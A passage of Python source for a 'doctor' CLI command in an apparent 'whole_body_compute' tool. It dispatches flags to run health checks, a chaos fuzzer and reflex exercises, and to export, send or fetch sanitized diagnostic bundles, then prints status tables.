    lines.append(top)
    lines.append(hdr)
    lines.append(mid)

    for s in steps:
        step_num = str(s.get("step", ""))
        organ = str(s.get("organ", ""))
        sub = str(s.get("subsystem", ""))[:col_sub]
        badge = "PASS" if s.get("passed") else "FAIL"
        lat = f"{s.get('latency_ms', 0.0):.1f}ms"
        det = str(s.get("details", ""))[:col_details]

        lines.append(
            f"│ {step_num:<{col_step}} │ {organ:<{col_organ}} │ {sub:<{col_sub}} │ {badge:<{col_status}} │ {lat:<{col_lat}} │ {det:<{col_details}} │"
        )

    lines.append(bot)
    elapsed = exercise_report.get("elapsed_ms", 0.0)
    lines.append(f"Closed-loop physiological reflex completed in {elapsed:.1f}ms\n")
    return "\n".join(lines)


def cmd_doctor(args: Any) -> int:
    """CLI Entry point for `body doctor` / `vifi doctor`."""
    is_json = bool(getattr(args, "json", False))
    do_fix = bool(getattr(args, "fix", False))
    do_fix_hooks = bool(getattr(args, "fix_hooks", False))
    is_full = bool(getattr(args, "full", False)) or do_fix
    is_organs = bool(getattr(args, "organs", False))
    is_exercise = bool(getattr(args, "exercise", False))
    is_chaos = bool(getattr(args, "chaos", False)) or bool(getattr(args, "gauntlet", False))
    socket_path = getattr(args, "socket", None)
    export_arg = getattr(args, "export", None)
    do_send = bool(getattr(args, "send", False))
    fetch_id = getattr(args, "fetch", None)
    days = max(1, int(getattr(args, "days", 7) or 7))
    raw_anon = getattr(args, "anonymize_paths", None)

    if do_fix_hooks:
        hook_res = dedupe_cursor_hooks()
        if is_json:
            print(json.dumps(hook_res, indent=2))
        else:
            print(f"[{hook_res['status'].upper()}] {hook_res['message']}")
        return 0

    # 0a. Fetch a previously submitted diagnostic bundle by receipt ID
    if fetch_id:
        from whole_body_compute.support_bundle import (
            DEFAULT_DIAGNOSTICS_DIR,
            fetch_diagnostic_bundle,
            validate_receipt_id,
        )

        try:
            clean_id = validate_receipt_id(str(fetch_id))
        except ValueError as exc:
            err_res = {"ok": False, "error": str(exc)}
            if is_json:
                print(json.dumps(err_res, indent=2))
            else:
                print(f"Error: {exc}", file=sys.stderr)
            return 1

        if export_arg not in (None, ""):
            save_target: Path | str = export_arg
        else:
            env_diag = wbc_path_env("WBC_DIAGNOSTICS_DIR")
            diag_dir = env_diag if env_diag is not None else DEFAULT_DIAGNOSTICS_DIR
            save_target = diag_dir / f"{clean_id}.json"

        res = fetch_diagnostic_bundle(clean_id, out_path=save_target)
        if is_json:
            print(json.dumps(res, indent=2))
        elif res.get("ok"):
            print(f"Fetched diagnostic receipt {res['receipt_id']} via {res.get('source', 'remote')}")
            if res.get("json_path"):
                print(f"  JSON (0600): {res['json_path']}")
            if res.get("markdown_path"):
                print(f"  Markdown (0600): {res['markdown_path']}")
        else:
            print(f"Fetch failed: {res.get('error', 'unknown error')}", file=sys.stderr)
        return 0 if res.get("ok") else 1

    # 0b. Export and/or Send sanitized diagnostic bundle
    if export_arg is not None or do_send:
        from whole_body_compute.support_bundle import (
            export_doctor_diagnostics,
            submit_support_feedback,
        )

        anonymize_paths = bool(do_send) if raw_anon is None else bool(raw_anon)
        out_payload: dict[str, Any] = {
            "ok": True,
            "window_days": days,
            "anonymize_paths": anonymize_paths,
        }
        if export_arg is not None:
            exp_res = export_doctor_diagnostics(
                out_path=(export_arg if export_arg != "" else None),
                days=days,
                anonymize_paths=anonymize_paths,
            )
            out_payload["export"] = {
                "markdown_path": exp_res["markdown_path"],
                "json_path": exp_res["json_path"],
                "permissions": exp_res["permissions"],
            }
            if not do_send:
                out_payload["bundle"] = exp_res["bundle"]

        if do_send:
            send_res = submit_support_feedback(
                category="diagnostics",
                anonymize_paths=anonymize_paths,
                days=days,
                include_organ_vitals=True,
            )
            out_payload["send"] = send_res
            if send_res.get("receipt_id"):
                out_payload["receipt_id"] = send_res["receipt_id"]
            if not send_res.get("ok"):
                out_payload["ok"] = False

        if is_json:
            print(json.dumps(out_payload, indent=2))
        else:
            if "export" in out_payload:
                exp = out_payload["export"]
                print("Exported sanitized diagnostic bundle (0600):")
                print(f"  JSON:     {exp['json_path']}")
                print(f"  Markdown: {exp['markdown_path']}")
            if do_send:
                sres = out_payload.get("send") or {}
                if sres.get("ok"):
                    print(f"Sent sanitized diagnostic bundle. Receipt ID: {sres.get('receipt_id', '')}")
                else:
                    print(f"Send failed: {sres.get('error', 'unknown error')}", file=sys.stderr)
        return 0 if out_payload.get("ok") else 1

    # 1. Adversarial Bot Gauntlet & Chaos Harness
    if is_chaos:
        try:
            from whole_body_compute.chaos_fuzzer import ChaosOrganFuzzer

            fuzzer = ChaosOrganFuzzer(verbose=not is_json)
            report = fuzzer.run_all()
        except ImportError:
            try:
                from scripts.chaos_organ_fuzzer import ChaosOrganFuzzer

                fuzzer = ChaosOrganFuzzer(verbose=not is_json)
                report = fuzzer.run_all()
            except ImportError:
                sys.path.insert(0, str(Path(__file__).resolve().parents[3] / "scripts"))
                from chaos_organ_fuzzer import ChaosOrganFuzzer

                fuzzer = ChaosOrganFuzzer(verbose=not is_json)
                report = fuzzer.run_all()

        if is_json:
            print(json.dumps(report, indent=2))
        return 0 if report["all_passed"] else 1

    # 2. Closed-Loop Physiological Reflex Exercise
    if is_exercise:
        report = exercise_10_organ_reflex_loop()
        if is_json:
            print(json.dumps(report, indent=2))
        else:
            print(format_reflex_exercise_table(report))
        return 0 if report["all_passed"] else 1

    # 3. 10-Organ Anatomical Health Audit
    if is_organs:
        organ_report = check_10_organs()
        if is_json:
            print(json.dumps(organ_report, indent=2))
        else:
            print(format_organ_doctor_table(organ_report))
        return 0 if organ_report["overall_status"] != "fail" else 1

    # 4. Standard Instant Pipe & Latency Diagnostics (<200ms)
    diag = run_diagnostics(full=is_full, socket_path=socket_path)

    if do_fix:
        actions = apply_doctor_fixes(diag)
        heal_receipt = diag.get("zero_dollar_self_heal_receipt")
        if actions:
            diag = run_diagnostics(full=is_full, socket_path=socket_path)
        if heal_receipt is not None:
            diag["zero_dollar_self_heal_receipt"] = heal_receipt

    if is_json:
        print(json.dumps(diag, indent=2))
        return 0 if diag["overall_status"] != "fail" else 1

    pipe_checks = diag["checks"][:4]
    print(format_doctor_table(pipe_checks, elapsed_ms=diag.get("elapsed_ms")))
    try:
        mem_check = check_memory_and_swap()
        mem_badge = {"pass": "", "warn": "", "fail": ""}.get(mem_check["status"], "[IDLE]")
        print(f"Memory & Swap: {mem_badge} {mem_check['details']}")
        if mem_check.get("recommended_action"):
            print(f"   ↳ {mem_check['recommended_action']}")
    except Exception:
        pass
    try:
        ssd_check = next(
            (c for c in diag.get("checks", []) if c.get("name") == "Storage SMART"),
            None,
        ) or check_storage_smart_health()
        ssd_badge = {"pass": "", "warn": "", "fail": ""}.get(ssd_check["status"], "[IDLE]")
        print(f"Storage SMART: {ssd_badge} {ssd_check['details']}")
        if ssd_check.get("recommended_action"):
            print(f"   ↳ {ssd_check['recommended_action']}")
    except Exception:
        pass
    try:
        hf_check = next(
            (c for c in diag.get("checks", []) if c.get("name") == "Headless Fleet FinOps"),
            None,
        ) or check_headless_fleet_guardrail()
        if hf_check.get("status") != "pass":
            hf_badge = {"pass": "", "warn": "", "fail": ""}.get(hf_check["status"], "[IDLE]")
            print(f"Headless FinOps: {hf_badge} {hf_check['details']}")
            if hf_check.get("recommended_action"):
                print(f"   ↳ {hf_check['recommended_action']}")
    except Exception:
        pass
    try:
        from whole_body_compute.local.reflex_gate import format_reflex_gate_status_lines

        print("\n".join(format_reflex_gate_status_lines()))
    except Exception:
        pass

    if is_full and len(diag["checks"]) > 4:
        status_icons = {
            "pass": "PASS",
            "warn": "WARN",
            "fail": "FAIL",
        }
        print("\nExtended System & Dependency Diagnostics")
        print("=" * 70)
        current_cat = None
        for c in diag["checks"][4:]:
            cat = c["category"]
            if cat != current_cat:
                print(f"\n[{cat}]")
                current_cat = cat
            icon = status_icons.get(c["status"], "[IDLE]")
            print(f"  {icon}  {c['name']:<34} | {c['details']}")
        print("\n" + "=" * 70)

    if diag["overall_status"] == "pass":
        print("All pipes warm and ready! Zero-hesitation voice layer active.\n")
        return 0
    elif diag["overall_status"] == "warn":
        print("[WARN] Operational with minor notices above.\n")
        return 0
    else:
        print("[FAIL] Critical issues detected. Run `body doctor --fix` to attempt auto-repair.\n")
        return 1
